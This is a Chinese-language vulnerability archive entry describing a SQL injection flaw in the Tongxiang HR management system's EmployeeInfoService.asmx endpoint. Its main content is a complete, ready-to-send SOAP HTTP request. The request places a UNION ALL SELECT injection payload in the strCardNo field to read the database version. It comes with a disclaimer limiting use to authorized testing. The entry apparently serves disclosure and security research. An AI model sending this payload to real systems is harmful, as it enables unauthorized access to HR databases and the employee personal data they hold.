---
title: 同享人力资源管理系统 EmployeeInfoService.asmx strCardNo SQL注入漏洞
cve: ''
severity: 中危
type: Injection
vendor: ''
product: 同享人力资源管理系统
published: '2024-08-05'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=755420
biupoc_url: https://poc.biu.life/ti/fFQyBoM1A86BMOY16T9zuYmY2wGAoj_wKWLBLsypfZ1o_0949ejzcioy9hEjjY6f99s8EQfggh4sSDg9ehmkpfeepiHb-aAv1BuXGuPqYY3oL_XhmVfxB2w8nBK4pmSpAwNzTS20CQOtn0ut
references: []
---

# 同享人力资源管理系统 EmployeeInfoService.asmx strCardNo SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fFQyBoM1A86BMOY16T9zuYmY2wGAoj_wKWLBLsypfZ1o_0949ejzcioy9hEjjY6f99s8EQfggh4sSDg9ehmkpfeepiHb-aAv1BuXGuPqYY3oL_XhmVfxB2w8nBK4pmSpAwNzTS20CQOtn0ut) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Injection
- **影响产品**：同享人力资源管理系统
- **收录日期**：2024-08-05
- **PoC 状态**：Public

## 描述

同享人力资源管理系统存在SQL注入漏洞。此漏洞是由于EmployeeInfoService.asmx对用户发送的请求缺乏校验导致的。

## PoC

```http
POST /Service/EmployeeInfoService.asmx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 474
Content-Type: text/xml; charset=utf-8
Soapaction: "http://tempuri.org/GetEmployeeByCardNo"
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3.1 Safari/605.1.15

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
 <soap:Body>
  <GetEmployeeByCardNo xmlns="http://tempuri.org/">
   <strCardNo>1' UNION ALL SELECT NULL,@@version,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--</strCardNo>
  </GetEmployeeByCardNo>
 </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2024/2024_同享人力资源管理系统-employeeinfoservice-asmx-strcardno-sql注入漏洞.http`](../../pocs/2024/2024_同享人力资源管理系统-employeeinfoservice-asmx-strcardno-sql注入漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=755420
- 无
